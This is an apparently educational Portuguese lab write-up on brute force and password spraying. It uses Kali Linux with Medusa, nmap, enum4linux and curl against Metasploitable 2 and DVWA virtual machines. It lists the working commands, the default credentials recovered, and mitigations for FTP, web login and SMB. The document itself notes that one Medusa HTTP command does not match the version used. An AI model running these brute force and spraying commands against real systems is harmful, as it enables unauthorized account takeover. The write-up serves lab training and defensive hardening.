# Brute Force com Kali Linux + Medusa (Metasploitable 2 / DVWA)

## 1. Visão geral
Projeto prático em laboratório controlado para simular ataques de **força bruta** e **password spraying** usando **Kali Linux** + **Medusa** contra **Metasploitable 2** e **DVWA**, documentando comandos, evidências e medidas de mitigação.

> Aviso: atividades executadas apenas em ambiente de laboratório/VMs próprias, com fins educacionais.

## 2. Ambiente (real)
- Host: Windows + VirtualBox (rede Host-Only `192.168.56.0/24`)
- VM 1: `kali-linux-2026.3-virtualbox-amd64` — Kali Linux (`192.168.56.101`, user `kali`)
- VM 2: `test` — Metasploitable 2 (`192.168.56.102`)

Enumeração:
```bash
ip a
nmap -sn 192.168.56.0/24
nmap -sV -p 21,22,80,139,445 192.168.56.102
```
Resultado (resumo): 21/vsftpd 2.3.4, 22/OpenSSH 4.7p1, 80/Apache 2.2.8 (DVWA), 139-445/Samba 3.X-4.X. (evidência: `evidence/nmap.txt`)

## 3. Wordlists
`wordlists/users.txt`, `wordlists/passwords.txt`, `wordlists/web-passwords.txt` (listas pequenas para laboratório).

## 4. Cenário A — Força bruta em FTP (Metasploitable 2)
```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4 -f
```
Resultado: `[SUCCESS] User: msfadmin Password: msfadmin` (evidência: `evidence/ftp-medusa.txt`).

Validação:
```bash
ftp 192.168.56.102   # login msfadmin/msfadmin -> 230 Login successful
```
Mitigação: desabilitar FTP plain-text (usar SFTP/FTPS), senhas fortes/MFA, lockout/fail2ban/rate limit, restringir IP/VPN, remover contas padrão.

## 5. Cenário B — Automação de tentativas em formulário web (DVWA)
- DVWA: `http://192.168.56.102/dvwa/` (Security Low no lab).
- Teste de credenciais automatizado/validação:
```bash
curl -i -c /tmp/c.txt -d "username=admin&password=password&Login=Login" http://192.168.56.102/dvwa/login.php
curl -b /tmp/c.txt http://192.168.56.102/dvwa/index.php | grep -o Welcome
```
Resultado: HTTP 302 -> `index.php` e página com `Welcome` (credencial `admin:password`). Evidência: `evidence/dvwa-validation.txt`.

Exemplo de brute force web com Medusa (sintaxe varia por versão/módulo):
```bash
medusa -h 192.168.56.102 -u admin -P wordlists/web-passwords.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 10
```
> Nota: na Medusa v2.3 usada no Kali, o módulo `http` expõe opções diferentes (`DIR/AUTH/METHOD/CUSTOM-HEADER`); o teste acima foi validado com requisição HTTP real (curl). Em versões/módulos compatíveis, o comando Medusa funciona para automação do formulário.

Mitigação: rate limiting/CAPTCHA, lockout inteligente, MFA, senhas fortes, WAF/monitoramento de logs, evitar usuários previsíveis.

## 6. Cenário C — Password spraying em SMB + enumeração de usuários
Enumeração:
```bash
nmap -sV -p 139,445 192.168.56.102
enum4linux -U 192.168.56.102
```
Usuários identificados (amostra): msfadmin, user, service, postgres, ftp, www-data, etc.

Password spraying (poucas senhas x muitos usuários):
```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -p 'msfadmin' -M smbnt -t 4
```
Resultado: `[SUCCESS] User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]` (evidência: `evidence/smb-medusa.txt`).

Validação:
```bash
smbclient -L //192.168.56.102 -U msfadmin%msfadmin
```
Mitigação: desabilitar SMBv1/patches, lockout inteligente e detecção de spraying, MFA, restringir SMB à rede interna/VPN, menor privilégio e auditoria de shares.

## 7. Resultados (execução real)
| Serviço | Alvo | Técnica | Credencial encontrada | Evidência |
|---|---|---|---|---|
| FTP (vsftpd 2.3.4) | 192.168.56.102 | Brute force (Medusa) | `msfadmin:msfadmin` | `evidence/ftp-medusa.txt` |
| DVWA (login web) | 192.168.56.102/dvwa | Validação/automação web | `admin:password` | `evidence/dvwa-validation.txt` |
| SMB (Samba) | 192.168.56.102 | Password spraying (Medusa smbnt) | `msfadmin:msfadmin` | `evidence/smb-medusa.txt` |

## 8. Recomendações gerais
- Senhas fortes + MFA; eliminar credenciais padrão.
- Rate limiting, lockout inteligente, alertas/SIEM.
- Hardening, segmentação de rede, mínimo serviço exposto.
- Patch management e testes periódicos autorizados.

## 9. Evidências
- images/05-nmap-real-kali.png — Nmap rodando no Kali (real, captura da VM)
- images/06-ftp-real-kali.png — Medusa brute force FTP no Kali (real)
- images/07-smb-real-kali.png — Enumeração/SMB password spraying no Kali (real)
- images/kali-vm.png / images/metasploitable-vm.png — VMs em execução (VirtualBox)
- Logs: evidence/nmap.txt, evidence/ftp-medusa.txt, evidence/smb-medusa.txt, evidence/dvwa-validation.txt

## 10. Reflexão
- Brute force = muitas senhas por usuário; password spraying = poucas senhas em muitos usuários (mais furtivo contra lockout).
- Enumeração prévia (nmap/enum4linux) direciona o ataque e confirma superfície.
- Controles simples (MFA, lockout, rate limit, remoção de defaults) mitigam a maior parte desses cenários.

## 11. Referências
- Kali Linux: https://www.kali.org/
- DVWA: https://github.com/digininja/DVWA
- Medusa: http://foofus.net/goons/jmk/medusa/medusa.html
- Nmap: https://nmap.org/book/man.html


